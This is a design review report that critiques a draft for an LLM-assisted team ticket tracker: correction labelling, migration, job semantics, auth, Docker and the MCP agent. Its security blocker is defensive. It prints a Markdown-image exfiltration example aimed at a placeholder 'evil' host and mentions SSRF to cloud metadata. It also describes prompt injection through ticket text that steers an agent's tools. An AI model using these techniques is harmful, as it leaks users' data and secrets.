# Goldfish Review Report (Product Design, Draft 1)

**Target:** `/home/shrinet82/projects/RSI/docs/process/product_design.md` (Draft 1, whole document). Context (read-only): `README.md`, `src/rsi/app.py`, `src/rsi/cli.py`, `src/rsi/arms/hybrid.py`, `src/rsi/arms/few_shot.py`, `src/rsi/providers/bedrock.py`, `src/rsi/interfaces.py`, `pyproject.toml`, and the previous review `docs/process/goldfish_review_ui.md`. Reviewers also read `src/rsi/triage/core.py`, `src/rsi/triage/prompt.py`, `src/rsi/ownership/team.py`, `src/rsi/providers/fake.py`, `src/rsi/config.py`, `tests/stage1/test_architecture.py` and `uv.lock` to check claims.
Line references: `D` = product_design.md; code references are `file:line` under `src/rsi/`. The synthesizer re-checked D72-D124 against the cited lines. Facts about the `mcp` SDK and Bedrock API keys come from the reviewers' knowledge of release history (no network access); they were not checked online.

## Reviewer Status

| Reviewer | Status |
| --- | --- |
| `egm-design` | completed |
| `egm-zoom-out` | completed |
| `egm-implementation-readiness` | completed |
| `egm-codebase-details` | completed |
| `egm-comprehension` | completed |

## Summary

* Blockers: 6 (B1, B2, B5 and B6 block M1; B3 and B4 block M4). Majors: 15. Nits: about 15 (grouped).
* **Overall verdict: NOT READY.** All five reviewers returned NOT READY.
* All five reviewers raised the same two central problems:
  * the rule that turns normal edits into corrections is ambiguous, and either reading biases the gate (B1);
  * the move from `rsi.app` to `rsi.core` is still a one-sentence claim (B2, the earlier UI review's B6).
* Reviewers confirmed these points as sound:
  * SQLite in WAL mode with one locked writer suits a team of about 50, given the details in M5.
  * Converse `toolConfig` exists in boto3 1.35.49 (botocore 1.35.99 in `uv.lock`), and Nova Lite supports tool use.
  * The `mcp` SDK allows Python 3.10, and its dependencies do not conflict with `jsonschema==4.23.0`.
  * The descriptions of the gate (D80) and of retrieval and the learner (D69-D70) match `app.py:255-281`.
  * `ProviderPaused` escaping the classifier (D105) matches `triage/core.py:57`.

### Section 12 check (are the earlier UI blockers fixed?)

| Earlier blocker | Claim (D164-D171) | Finding |
| --- | --- | --- |
| B1 text-hash ids | fixed | Fixed for new data (D39, D50). Integer ids crash `triage/core.py:46` (`",".join(ex_ids)`). Existing text-keyed rows have no stated path (B2). |
| B2 shared connection | fixed | Partly fixed. Not stated: lock scope, `check_same_thread=False`, `busy_timeout`, CLI writes alongside the server, `improve` computing outside the lock. D106 also contradicts itself (M5). |
| B3 lost or stuck work | fixed | Partly fixed. The jobs table is right. Leases, idempotency and the claim timestamp are missing, and `ProviderPaused` uses up attempts (B5). |
| B4 unsafe localhost default | fixed | Mostly fixed. Proxy, session and setup-link gaps remain (M7). |
| B5 audience | fixed | Fixed (a team on a server). |
| B6 "`rsi.app` unchanged" | fixed | **Not fixed.** There is still no change list and no v0 path (B2). |

Majors from the earlier review that are still open and not tracked in section 12:
* M3: confirmation bias. Now worse (B1).
* M6: single-flight improve and repeated testing. Now worse with the automatic run (M4).
* M10: cost data.
* M11: SSE contract.
* M12: API schema.
* M14: assignee snapshot.
* M15: Learning page metrics.
* M17: refit on every call.
* M18: files and dependency pins.
* M19: terms and tests.

---

## Blockers

### B1. Corrections from normal edits produce biased labels, and auto mode makes silence look like confirmation - Severity: Blocker
* **Reviewer Lens:** all five
* **Affected Scope:** D11, D45, D74, D76-D78, D81, D175; `app.py:103`, `app.py:243-253`, `app.py:292-298`; `arms/hybrid.py:54-68`, `arms/hybrid.py:100-107`; `README.md:79`
* **Discrepancy Description:**
  * D78 ("Closing a ticket makes its current area and priority final") has two readings, and each one breaks the gate.
  * **(a) Closing writes a correction.** In auto mode (D74) every untouched ticket becomes a label equal to the system's own output, including fields the learner set.
    * The learner trains on its own answers.
    * Retrieval examples (`few_shot.py:23-44`) copy them.
    * In `joint_oks`, the current settings score 1 on those rows. The gate is then pushed toward locking in the status quo or toward over-trusting the learner.
  * **(b) Closing writes nothing.** Auto mode then yields only the agent's mistakes, which is the skew `README.md:79` already names.
    * The current settings score near 0 on judge rows, so almost any candidate clears the minimum gain.
    * "Cannot silently get worse" (`README.md:11`) is then hollow.
  * **Suggest mode:** "accept" (D76) writes a label equal to a suggestion that may be the learner's own override. This is the earlier M3, still unresolved.
  * Cases with no defined behaviour:
    * **Partial edits.** `corrections.area` and `priority` are both NOT NULL (`app.py:103`), so editing one field silently confirms the other.
    * **Late edits.** Edits made for later reasons, such as an escalation a week on or a reorg, become triage labels.
    * **Edits before a suggestion exists.** An edit made while triage is pending or has failed is dropped by "provided the ticket has a suggestion" (D77).
    * **Race.** In auto mode the triage job can overwrite a field the human set before it finished.
    * **Done versus closed, and reopen.**
    * **Counting.** "50 new corrections" (D81) is undefined when rows are replaced in place.
    * **Assignee.** D11 says the agent learns "from every human edit", but assignee edits are not learned.
  * `corrections` (D45) has no `kind`, no provenance (LLM or learner, per field) and no `final` flag, so none of these cases can be separated afterwards.
* **Rationale & Recommendation:** Decide this before M1, because it fixes the schema.
  * Add a state table: mode (suggest, auto) x event (accept, field edit, close untouched, reopen, edit after close, auto-apply) x suggestion state (pending, done, failed, LLM said not-a-ticket). Each cell gives the exact row written.
  * Add `kind`, `corrected_by` (not `by`), per-field `source` and `corrected_at` to `corrections`, plus an append-only log.
  * Never treat silence or closing as a label. Keep implicit rows out of the gate, or score the gate only on rows a human reviewed.
  * Auto mode must not overwrite a field a human has set: compare-and-set on `updated_at`. An edit made before the suggestion lands counts as the correction.
  * Define partial edits per field.
  * Define "new" as `corrected_at` after the last attempt.
  * Make `suggest` the fixed v1 default and answer Q1 (D175). Several reviewers suggest deferring `auto`.

### B2. No mapping from today's `rsi.app` workspace to the new domain (the earlier B6 is not fixed) - Severity: Blocker
* **Reviewer Lens:** all five
* **Affected Scope:** D32-D50, D38-D39, D83, D99, D121, D171; `app.py:27`, `app.py:61-85`, `app.py:96-109`, `app.py:120`, `app.py:144-198`, `app.py:202-237`, `app.py:292-298`; `triage/core.py:15-46`; `ownership/team.py:26-58`; `triage/prompt.py:33-63`; `tests/stage1/test_architecture.py:52-54`
* **Discrepancy Description:**
  * **How the core works today:** `Workspace.open` needs `team.yaml`, `prompt.md` and `config.yaml`, and `load_settings` rejects unknown keys. That covers about 20 settings, including `model`, `examples_k`, `learner_min_labels`, `gate_min_corrections`, `gate_alpha` and `seed`. The classifier's schema comes from `Team.areas`, `Team.priorities` and `Team.version`.
  * **What the design changes:**
    * areas move to a database table whose owner is a user id;
    * priorities are fixed at P1-P3 (D39), whereas `team.py:31` makes them configurable;
    * configuration becomes "entirely environment variables" (D121), yet admins also manage "the agent's settings" (D24, D61).
  * **What it does not say:**
    * where the prompt and the gate and learner settings live, and which settings can change at runtime;
    * how a `Team` is built from database rows;
    * which text is classified and learned from: title plus body, frozen at triage time or the current text;
    * whether corrections key areas by id or by name (`corrections()` drops unknown names, `app.py:194`);
    * how `_gate_rows` and `corrections()` change now that the LLM fields live in `suggestions`;
    * what happens to an existing `rsi.db`, whose `tickets` table (`ticket_id TEXT`) clashes by name with the new `tickets` table;
    * whether the CLI keeps its yaml workspace;
    * the signatures of `triage_one`, `record_correction` and `improve`.
  * **Code conflict:** integer ids raise `TypeError` at `triage/core.py:46` on the first triage that retrieves an example.
  * **Prompt text:** the shipped prompt says "You sort messages from a team chat" (`app.py:47`).
* **Rationale & Recommendation:** Add a section titled "From `rsi.app` to `rsi.core`". It should contain:
  * an old-to-new table and column mapping;
  * a settings table: each setting's source (environment, database or file), whether it can change at runtime, and who can change it;
  * a database-to-`Team` adapter (version, owner, priorities);
  * the text rule, for example `title + "\n\n" + body` frozen in `suggestions`;
  * the new gate-row query;
  * the integer-id fix, with a test;
  * the CLI's fate, the v0 migration or an explicit "fresh database only" decision, and whether `test_architecture.py:52-54` changes;
  * a test for each changed function.

### B3. Tool use does not fit `ModelProvider`, and the "Bedrock API key" does not work on boto3 1.35.49 - Severity: Blocker (for M4)
* **Reviewer Lens:** `egm-codebase-details`, `egm-implementation-readiness` (Blocker); `egm-design`, `egm-zoom-out`, `egm-comprehension` (Major)
* **Affected Scope:** D90-D93, D99, D121; `interfaces.py:65-92`; `providers/bedrock.py:1`, `providers/bedrock.py:35`, `providers/bedrock.py:47-50`, `providers/bedrock.py:60-102`; `providers/fake.py:40-60`; `app.py:68`; `pyproject.toml:14`
* **Discrepancy Description:**
  * **Interface:** `complete(ModelRequest)` carries one system string and one user string. `BedrockProvider` sends a single user message, keeps only text blocks and ignores `stopReason`. A tool loop needs multi-turn messages, `toolConfig` and `toolUse`/`toolResult` blocks, so "stays `ModelProvider`" (D99) is false.
  * **Token limit:** the agent would get `max_tokens_classifier` = 200.
  * **Tests:** `FakeProvider` cannot drive a tool loop, so the tests at D146 have no fake.
  * **Credentials:** Bedrock API keys (bearer token, `AWS_BEARER_TOKEN_BEDROCK`) arrived in botocore around mid-2025 (about 1.39). The pinned 1.35.x cannot use them, and `bedrock.py:35` always builds a profile session.
* **Rationale & Recommendation:**
  * Add a `ToolUseProvider` protocol, for example `converse(messages, tools, system, max_tokens, caller) -> {blocks, stop_reason, usage}`. Give it its own model and token settings, the retry and `ProviderPaused` rules for use mid-loop, and a scripted fake.
  * Either bump boto3 (and say the research tests must stay green) or drop the API-key option.
  * Document which credentials work in the container.

### B4. The MCP safety model is statements, not mechanisms - Severity: Blocker (for M4)
* **Reviewer Lens:** `egm-design` (Blocker for M4); `egm-zoom-out`, `egm-comprehension`, `egm-implementation-readiness` (Major)
* **Affected Scope:** D12, D26, D62, D87-D97, D137, D139
* **Discrepancy Description:**
  * **Command execution:** an admin can enter a stdio "command" in the web UI (D62, D88). That is arbitrary command execution inside the container, including from a stolen admin session.
  * **Secrets:** "Environment variable names for its secrets" can name `AWS_SECRET_ACCESS_KEY` or `RSI_SECRET_KEY` and send it to any command or URL.
  * **SSRF:** HTTP URLs can reach internal addresses, including 169.254.169.254.
  * **Read-only:** "read-only by convention" (D89) is not enforced. MCP `readOnlyHint` is untrusted, and a tool allowlisted by name can change later.
  * **Untrusted input:** "Tool results are data, and the system prompt says so" (D95) is a prompt line, not a control. Ticket titles and bodies, written by any Member or a connector, are untrusted too and can steer which tools run and with what arguments, moving data from one tool to another.
  * **Data leaks:**
    * Agent comments are readable by Viewers.
    * A Markdown image (`![](https://evil/?q=...)`) leaks data unless nh3 and the CSP restrict `img-src`.
    * Truncated results in `tool_calls` may store secrets or personal data, which contradicts D139.
* **Rationale & Recommendation:**
  * Define stdio servers only in deploy-time config or environment, never in the UI.
  * Pass secrets only through a fixed prefix (`RSI_MCP_<NAME>_*`).
  * Allowlist hosts and block private and link-local ranges.
  * Validate tool arguments against each tool's schema.
  * Wrap and truncate results before they go to the model.
  * Strip remote images and links from agent comments, and set `img-src 'self'`.
  * Check citations mechanically against `tool_calls` ids.
  * Add a threat table (threat, mechanism, test).

### B5. Job worker semantics: no leases, no idempotency, and pauses use up attempts - Severity: Blocker
* **Reviewer Lens:** `egm-implementation-readiness` (Blocker); `egm-design`, `egm-zoom-out`, `egm-comprehension`, `egm-codebase-details` (Major)
* **Affected Scope:** D47, D81, D98, D103-D105; `providers/bedrock.py:84`, `providers/bedrock.py:93-94`
* **Discrepancy Description:**
  * **Re-runs:** "A `running` job older than its timeout returns to `queued`" (D104), but a thread cannot be killed. The slow job keeps running while its copy runs too, which can mean:
    * a second `suggestions` row;
    * a duplicate agent comment and repeated tool calls;
    * a duplicate `promotions` attempt;
    * auto-apply over a human edit.
  * **Missing claim data:** `jobs` has no `claimed_at`, no timeout is given for any kind, and reclaim is not tied to startup or to a period.
  * **Pauses:** `ProviderPaused("login_expired")` uses up 5 attempts and mass-fails the backlog. `ProviderError(config)` should not retry at all.
  * **Claim SQL:** `UPDATE ... RETURNING` with a LIMIT needs a non-default build flag; use `WHERE id=(SELECT ... LIMIT 1)`. RETURNING needs SQLite 3.35 or later.
  * **Unstated:**
    * how `suggestions.status` relates to `jobs.status`;
    * whether editing a title or body re-triages;
    * who schedules the periodic `improve` and `connector_poll` jobs.
* **Rationale & Recommendation:** Add a job-kind table with these columns: timeout, maximum attempts, which errors retry, lane or priority, idempotency key (for example `suggestions(ticket_id)` UNIQUE, one comment per `job_id`, single-flight `improve`) and effect on the ticket. Also:
  * reclaim only at startup, or use a heartbeat lease with an attempt token checked before commit;
  * treat `ProviderPaused` as a global pause with a banner that does not count as an attempt;
  * give the backoff formula;
  * specify the scheduler.

### B6. No DDL, routes, file list, dependency pins or test assertions - Severity: Blocker
* **Reviewer Lens:** `egm-implementation-readiness` (Blocker); `egm-zoom-out`, `egm-design`, `egm-codebase-details`, `egm-comprehension` (Major)
* **Affected Scope:** D32-D50, D52-D64, D133-D134, D142-D160; `pyproject.toml:7-28`
* **Discrepancy Description:**
  * **Schema:** section 3 lists "key fields" only. It gives no types, NULL rules, keys, foreign keys, indexes or enum CHECKs. `suggestions` has no primary key and no columns ("learner answer and probabilities" is prose).
  * **Missing tables:** the FTS5 table and its triggers, auth and invite tokens, login attempts.
  * **Column naming:** `corrections.by` is an SQL keyword (already flagged in the earlier B6).
  * **HTTP:** there is no route table, no form or JSON schemas, no htmx partials and no error codes (earlier M12). Examples: accept, field edit, board drag, link create and delete, "Try to improve now", job retry, admin CRUD, a 409 for stale edits, a 503 when paused.
  * **Files:** none listed for `rsi.core`, `rsi.web`, templates, vendored htmx, `rsi.agent.*`, `rsi.connectors`, `deploy/*`, the Dockerfile, CI, migrations or tests. The project rule treats plan file lists as an allowlist.
  * **Dependencies not named or pinned:** fastapi, uvicorn, jinja2, python-multipart, argon2-cffi, nh3, a Markdown library, httpx, mcp. No extras group is given.
  * **Tests:** they are topics, not cases with assertions (earlier M19).
* **Rationale & Recommendation:** Add these before M1:
  * a `001_initial.sql` DDL appendix;
  * a route table: method, path, role, request, response, errors;
  * a Files section marking each file new or modified;
  * a pinned dependency block, checked with `uv lock`;
  * a test table per milestone: name, setup, assertion.

---

## Majors

### M1. M1 is too large for its estimate, and the order puts the first-admin setup and install last - Severity: Major
* **Reviewer Lens:** all five
* **Affected Scope:** D7-D13, D132, D150-D160
* **Discrepancy Description:**
  * **Size:** M1 bundles about 15 subsystems into 12-14 blocks of 25 minutes (5-6 hours): service extraction, migrations, the full auth stack, users, areas, tickets, comments, links, events, FTS5, a drag board, triage, corrections and the durable worker. The earlier review estimated 14-20 blocks for a much smaller single-user UI. A realistic M1 is 25 blocks or more, before the blockers above are costed.
  * **Order:** the setup link that creates the first admin is in M5 (D158), so M1 cannot be logged into or tested end to end. D160 calls M1 plus M5 the minimal product, yet M5 comes after chat and the agent.
* **Rationale & Recommendation:**
  * The smallest useful release: auth and users, areas, tickets with comments and status, the ticket page and "my work", triage in suggest mode with explicit accept and edit, improve with history, and a Docker install.
  * Suggested order: M1a (service layer, migrations, jobs, setup link, `rsi serve`), M1b (auth and pages, triage and corrections), M5 install, a pilot with a real team, the Learning page, and then the agent. Chat comes last or is deferred.
  * Give exit criteria per milestone and re-estimate after Draft 2.

### M2. MCP, connectors and chat are premature for v1; no alternatives section; cold start undercuts the promise - Severity: Major
* **Reviewer Lens:** `egm-zoom-out`, `egm-design`
* **Affected Scope:** D10, D12, D15-D16, D39 (`source=connector`), D47 (`connector_poll`), D75, D85-D99, D134, D157; `app.py:78-79`; `cli.py:23-27`; `README.md:63`
* **Discrepancy Description:**
  * **Out-of-scope plumbing:** connectors are out of scope (D15), yet v1 ships them anyway:
    * an MCP client with two transports;
    * admin screens;
    * `tool_calls`;
    * a connector interface with only a test double;
    * `connector_poll`;
    * `source=connector`.
  * **Unproven demand:** nothing shows that teams need context fetching.
  * **No alternatives:** the feature-spec Alternatives Rule fails. These choices are not weighed:
    * a tracker add-on versus a standalone system;
    * chat in v1 versus deferred;
    * SQLite versus Postgres;
    * an in-process worker versus a separate process.
  * **Cold start:** a fresh install has 0 corrections. The learner needs 30, the gate 60, and the README says about 1,000 are needed to beat the LLM on priority. Import is out of scope, so "self-improving" cannot show for months.
* **Rationale & Recommendation:**
  * Cut M4, connectors, `connector_poll`, `source=connector` and API tokens from v1, and keep `jobs.kind` open for them.
  * Make "Gather context" the first v1.1 feature.
  * Add an alternatives section.
  * Add a JSONL or CSV import of historical tickets with final labels; the CLI `--jsonl` already exists.
  * Defer chat, or reduce it to an intake box.

### M3. `is_ticket` and `needs_human` have no meaning for tickets created on purpose - Severity: Major
* **Reviewer Lens:** `egm-zoom-out`, `egm-comprehension`, `egm-codebase-details`, `egm-design`
* **Affected Scope:** D44, D59-D60, D68, D74; `app.py:47-49`, `app.py:219-225`; `arms/hybrid.py:101-106`, `arms/hybrid.py:126`; `triage/core.py:57-58`
* **Discrepancy Description:**
  * **No suggestion:** the prompt asks "is this a ticket?". If the answer is `is_ticket=false` or `needs_human`, there is no area or priority.
  * **Gate effect:** such rows score 0 for both arms in the gate but still count toward the 60-correction minimum.
  * **Errored calls:** a `ProviderError` comes back as an errored `needs_human` classification, which would be stored as a "done" suggestion with no fields.
  * **UI and auto mode:** what the panel shows, and what auto mode applies, is undefined.
* **Rationale & Recommendation:**
  * For web and API tickets, force or ignore `is_ticket` and ask only for area and priority; keep the chatter check for chat-to-ticket.
  * Store errored classifications as failed and retryable.
  * Say how the gate treats these rows.

### M4. Automatic and on-demand improve repeat the significance test with no single-flight guard - Severity: Major
* **Reviewer Lens:** all five
* **Affected Scope:** D61, D79-D82; `app.py:255-281` (seed `cfg.seed+len(rows)` at `app.py:267`)
* **Discrepancy Description:**
  * Every automatic run (each 50 corrections) and every button press is another test at alpha 0.05 on mostly the same rows, so false promotions accumulate over the life of an install.
  * The seed rule makes a rerun at the same count repeat its result.
  * Not stated:
    * a single-flight guard (earlier M6);
    * whether the button bypasses the once-a-day limit;
    * a minimum number of new labels per run.
* **Rationale & Recommendation:**
  * Require N new corrections since the last attempt for both the button and the automatic run.
  * Run one improve at a time.
  * Record the judge-split size per attempt.
  * Document a repeated-testing policy or tighten alpha.
  * Consider deferring automatic runs.

### M5. SQLite concurrency details are missing, and D106 contradicts itself - Severity: Major
* **Reviewer Lens:** `egm-implementation-readiness`, `egm-codebase-details`, `egm-design`, `egm-comprehension`, `egm-zoom-out`
* **Affected Scope:** D55, D83, D103, D106-D107; `app.py:137-141`, `app.py:212`
* **Discrepancy Description:**
  * **Contradiction:** D106 says "one write connection guarded by a lock" and also "no shared connection across threads". The request threads and the worker thread do share that writer.
  * **Not stated:**
    * `check_same_thread=False`;
    * that the lock covers BEGIN IMMEDIATE to commit, not single statements;
    * that read-modify-write steps (`events.old`, then the correction) read on the writer inside the lock;
    * the PRAGMAs: `foreign_keys`, `busy_timeout`, `synchronous`, WAL;
    * that model and MCP calls and `improve`'s computation never hold the lock;
    * optimistic concurrency: two editors silently overwrite each other, with no version column and no 409;
    * whether the CLI or `rsi backup` may write while the server runs (that would be a second-process writer);
    * `--workers 1`;
    * the minimum SQLite version (3.35 for RETURNING) and FTS5 availability, both checked at startup.
  * **Schema on open:** `open_db` runs `executescript(SCHEMA)` on every open, which commits implicitly.
  * **Scale claim:** the 100,000-ticket claim has no performance test.
* **Rationale & Recommendation:**
  * Specify a `db.write()` context manager (lock, BEGIN IMMEDIATE, commit) and the PRAGMAs.
  * Use version-checked updates.
  * Pin one uvicorn process.
  * State the CLI rule: read-only, refused, or `busy_timeout`.
  * Add startup checks for the SQLite version and FTS5.

### M6. One worker lane blocks triage behind slow jobs; learner caches are rebuilt every call or go stale - Severity: Major
* **Reviewer Lens:** all five
* **Affected Scope:** D68, D77, D80-D81, D92, D103-D105; `app.py:202-209`, `app.py:255-308`; `arms/hybrid.py:54-59`; `arms/few_shot.py:28-37`; `providers/bedrock.py:62-80`
* **Discrepancy Description:**
  * **Head-of-line blocking:** a 3-minute `gather_context`, a CPU-bound `improve` (5 folds, a 12x12 grid, 2,000 resamples, holding the GIL) and inline Bedrock retry sleeps all delay triage for every new ticket.
  * **Learner reuse, two bad options:**
    * Rebuild the provider, Retriever and Learner per call as `Workspace.triage` does today. That refits TF-IDF and logistic regression on every ticket (earlier M17).
    * Keep them alive. The fit cache is keyed only on sorted label ids, so a correction replaced in place (same id, new area, D77) is never learned.
  * **Threads:** sync endpoints that stream SSE would use up anyio's default 40-thread pool.
* **Rationale & Recommendation:**
  * Use separate lanes: triage on its own; context and improve on others, with `improve` at concurrency 1 or in a subprocess.
  * Keep one provider, Retriever and Learner per process, keyed on (id, area, priority, text) or on a corrections version counter.
  * State the async or sync model for endpoints.

### M7. Auth, session, setup-link and invite flows are underspecified, especially behind a proxy - Severity: Major
* **Reviewer Lens:** all five
* **Affected Scope:** D24, D28, D36-D37, D121, D124, D128-D139
* **Discrepancy Description:**
  * **Setup token:** its storage, hashing and expiry are not given, nor whether it regenerates on restart while no admin exists. It is printed to logs that may be shipped elsewhere, which contradicts D139, and `logs | grep` misses it after log rotation.
  * **Invites and resets:** invite links have no table, expiry or single-use rule, and there is no password reset.
  * **Sessions:**
    * ids are stored raw while API tokens are hashed;
    * there is no rotation at login and no absolute lifetime;
    * sessions are not revoked on deactivation, password change or role change.
  * **Behind a proxy:**
    * "Secure when HTTPS" is never true, because the app sees HTTP;
    * per-IP rate limiting puts everyone in one bucket;
    * per-account lockout lets anyone lock out any user;
    * where rate-limit state is kept is not stated.
  * **Other gaps:**
    * the Host check when `RSI_BASE_URL` is unset or wrong;
    * the Docker healthcheck failing the Host check;
    * last-admin protection;
    * `RSI_SECRET_KEY` has no stated use, since sessions are random database ids.
* **Rationale & Recommendation:**
  * Write each flow as numbered steps.
  * Add `auth_tokens(kind setup|invite|reset|api, token_hash, user_id, expires_at, used_at)` and `login_attempts`.
  * Derive cookie security from the scheme of `RSI_BASE_URL`, and add `RSI_TRUSTED_PROXIES`.
  * Use progressive delay per account rather than lockout.
  * Hash, rotate and revoke sessions, with an absolute expiry.
  * Exempt `/healthz` from the Host check.
  * Add `rsi create-admin` and `rsi setup-link` commands.
  * Auto-generate the secret into `/data`, or drop it.

### M8. CSRF versus API tokens is ambiguous, and no API is defined - Severity: Major
* **Reviewer Lens:** `egm-comprehension`, `egm-design`, `egm-implementation-readiness`
* **Affected Scope:** D39 (`source=api`), D133-D134, D137
* **Discrepancy Description:**
  * **"Header token"** could mean the CSRF token or the API token. It is not said whether bearer requests skip CSRF.
  * **Login and setup forms** have no CSRF, because the token is per session.
  * **htmx** has no stated way to attach the token.
  * **The CSP** conflicts with htmx's injected indicator styles and with `hx-on`.
  * **API scope:** API tokens and `source=api` exist, but no API endpoints do.
* **Rationale & Recommendation:**
  * Cookie-authenticated requests need the CSRF header or field; bearer requests skip it.
  * Use an Origin check or a pre-session token for login.
  * Use `hx-headers` from a meta tag, set `includeIndicatorStyles=false`, ban `hx-on`, and vendor htmx locally.
  * List the API endpoints, or defer the API and API tokens.

### M9. The Docker install path has first-run traps - Severity: Major
* **Reviewer Lens:** all five
* **Affected Scope:** D111-D124
* **Discrepancy Description:**
  * **Unpinned fetch:** the compose and `.env` files are fetched from `main` with no version pin, and neither file exists yet.
  * **Missing settings:** `.env` must set `RSI_BASE_URL`, or the Host check rejects every page, and `RSI_SECRET_KEY`. "Fill in the LLM key" mentions neither.
  * **Credentials:**
    * an AWS profile needs `~/.aws` mounted;
    * the EC2 instance role is often unreachable from a container (IMDSv2 hop limit 1);
    * the API-key option does not work (B3).
  * **Compose details not given:** the published port, volume UID permissions, healthcheck and restart policy.
  * **Caddy:** how it is enabled, its 80/443 conflicts, and how `RSI_DOMAIN` relates to `RSI_BASE_URL`.
  * **Backup and restore:**
    * "Copy a backup file" before migrations can tear while WAL is active; use the backup API;
    * the pre-migration backup has no retention rule;
    * `rsi restore` does not say whether the server must be stopped;
    * the Docker backup command is not given.
  * **Non-Docker path:** `uv tool install rsi` assumes a PyPI release under a name that may be taken.
  * **stdio MCP servers:** they need Node or uvx, which a slim image lacks.
* **Rationale & Recommendation:**
  * Pin the image tag.
  * Ship a complete annotated `.env.example`.
  * Auto-generate the secret and default `RSI_BASE_URL`, with a clear startup error otherwise.
  * Use a compose profile for Caddy.
  * Give the exact backup and restore commands.
  * Install from git, or confirm the package name.
  * State that v1 supports HTTP MCP servers in Docker.

### M10. MCP SDK runtime model and dependency pins are unspecified; Python 3.10 is end of life - Severity: Major
* **Reviewer Lens:** `egm-codebase-details`, `egm-implementation-readiness`, `egm-design`, `egm-zoom-out`
* **Affected Scope:** D87-D93, D97, D118, D146; `pyproject.toml:7-15`
* **Discrepancy Description:**
  * **Async bridge:** the `mcp` SDK is async (anyio), while the worker thread and boto3 are sync. Undefined:
    * the event loop per job;
    * the `stdio_client` context lifecycle;
    * how subprocesses are spawned and reaped;
    * how the 60 s and 3 min limits are enforced (`read_timeout_seconds`).
  * **Pins:** streamable HTTP needs mcp 1.8 or later. mcp pulls in pydantic 2, starlette, sse-starlette, httpx and uvicorn, which must resolve with the FastAPI pin.
  * **Python version:** CPython 3.10 reached end of life in October 2026, before this design's date, yet `requires-python` is `>=3.10,<3.11` for an internet-facing auth service.
* **Rationale & Recommendation:**
  * Pin mcp and fastapi together with `uv lock` before M4, and document the starlette constraint.
  * Specify the async bridge.
  * Decide the Python version (3.12 suggested) and re-lock with the research tests green.

### M11. State machines, event vocabulary and open questions Q1/Q2 are undefined - Severity: Major
* **Reviewer Lens:** `egm-implementation-readiness`, `egm-design`, `egm-comprehension`, `egm-zoom-out`
* **Affected Scope:** D39, D42-D44, D54-D55, D78, D175-D176
* **Discrepancy Description:**
  * **Status and suggestion state:** not defined:
    * the ticket status transitions;
    * who may make each one;
    * done versus closed;
    * board drag rules;
    * reopen;
    * the suggestion states (pending, done, failed, accepted, dismissed) and the "needs review" query.
  * **Events:** the `events.kind` vocabulary and the formats of `old` and `new` are missing.
  * **Creation:** whether a human may set the area at creation and skip triage.
  * **Open questions:** Q1 (suggest or auto) changes the correction rules (B1). Q2 (several projects) changes every table's keys. Both need a decided default before the M1 DDL.
* **Rationale & Recommendation:**
  * Add transition tables and an enumerated event list.
  * State the create-flow rule.
  * Record the defaults: Q1 = suggest, Q2 = one workspace.

### M12. Section 12 overstates the fixes and drops the earlier Majors - Severity: Major
* **Reviewer Lens:** all five
* **Affected Scope:** D162-D171
* **Discrepancy Description:** B2, B3 and B6 are marked fixed, but they are partly fixed or not fixed (see the Section 12 check above). The earlier review's 19 Majors are not tracked. M3, M6, M10, M11, M12, M14, M15, M17, M18 and M19 still apply.
* **Rationale & Recommendation:** Extend section 12 to every earlier finding, marking each fixed (with the line), deferred or not applicable.

### M13. Cost controls are not quantified, and the cost of triage is discarded - Severity: Major
* **Reviewer Lens:** `egm-design`, `egm-comprehension`, `egm-implementation-readiness`
* **Affected Scope:** D92, D140; `providers/bedrock.py:102`
* **Discrepancy Description:**
  * The "capped token budget" has no number.
  * There is no per-user or per-day cap on Gather context, so Members can trigger it repeatedly.
  * The size of each tool result sent to the model is not given; only the stored copy is truncated.
  * `ModelResponse.cost_usd` is computed but never stored (earlier M10).
* **Rationale & Recommendation:**
  * Set numbers, for example about 30k input tokens per run, 8 KB per tool result sent to the model, and N runs per user per day.
  * Add a `model_calls` table for every caller.

### M14. Live updates (SSE) have no contract - Severity: Major
* **Reviewer Lens:** `egm-implementation-readiness`, `egm-zoom-out`, `egm-design`, `egm-comprehension`
* **Affected Scope:** D64, D155
* **Discrepancy Description:**
  * Undefined: the event names, authentication, heartbeat, replay and threading.
  * Sync handlers for about 50 open tabs would use up the default thread pool.
  * The earlier M11 still applies.
* **Rationale & Recommendation:**
  * Either cut SSE from v1 in favour of `hx-trigger="every 5s"` polling,
  * or specify an async SSE contract that never touches SQLite in the generator.

### M15. Terms are undefined, sections contradict each other, and the first-run and "related" features are unspecified - Severity: Major
* **Reviewer Lens:** `egm-comprehension`, `egm-codebase-details`, `egm-zoom-out`
* **Affected Scope:** D3, D11-D12, D38, D42, D47, D50, D58, D60-D61, D68-D70, D75, D80, D89, D97-D98, D105, D107, D150; `arms/few_shot.py:12-44`
* **Discrepancy Description:**
  * **Undefined terms** (earlier M19):
    * gate, learner, gate-approved thresholds, cross-fitted, rank and judge split;
    * `settings_json`, `InboundItem`, test double, `ProviderPaused`;
    * MCP (never expanded);
    * elephant and goldfish (process jargon);
    * 25-minute blocks;
    * "promotions: as in `rsi.app` today".
  * **Contradictions:**
    * D11 says the agent "proposes assignee", but it is the area's default, which may be null.
    * D12 says it "never acts", but that rests only on a convention (D89).
    * D97 says "human-triggered only", but `connector_poll` is an automatic job kind (D47, D98).
  * **First run and empty states:**
    * no areas;
    * no default assignee;
    * too few labels for the learner or the gate;
    * a missing LLM key.
  * **Chat to ticket:** which fields map to title and body, who the reporter is, and whether a message can become a ticket twice.
  * **"Possibly related":** it cannot reuse `Retriever` as described. That class drops exact-text matches, which are exactly the duplicates wanted. It searches only correction dicts and refits on every key change, which at 100,000 tickets means every new ticket. No threshold, k or storage for dismissed pairs is given.
* **Rationale & Recommendation:**
  * Add a glossary that links the README's "How it works" section.
  * Fix the three contradictions.
  * Add a first-run checklist and the behaviour of each empty state.
  * Define the chat-to-ticket mapping.
  * Specify a separate index for "possibly related" (or FTS5/bm25), or defer the feature.

---

## Nits (grouped)

**Schema and naming**
* Actors are represented two ways (D41, D43). `comments.author_id` is null for the agent, while `events.actor` holds the string `agent` in a user-id column. Use one convention: `actor_user_id` plus `actor_kind`, or a single agent user row.
* `corrections.by` and `at` (D45). Use `corrected_by` and `corrected_at`, matching `app.py:103`.
* `rsi.core` (D83) is easy to confuse with the existing `rsi.triage.core`.
* `tests/stage1/test_architecture.py:52-54` requires that only `admin.py` writes `team.yaml`. Say whether `team.yaml` is retired.

**Small undefined behaviours**
* The assignee does not follow an area edit, and the earlier M14 (assignee snapshot) is not addressed.
* The Learning page metrics (D61) are undefined (earlier M15).
* The Viewer role (D25-D26) is speculative for a team of 50. Members plus admins are enough.
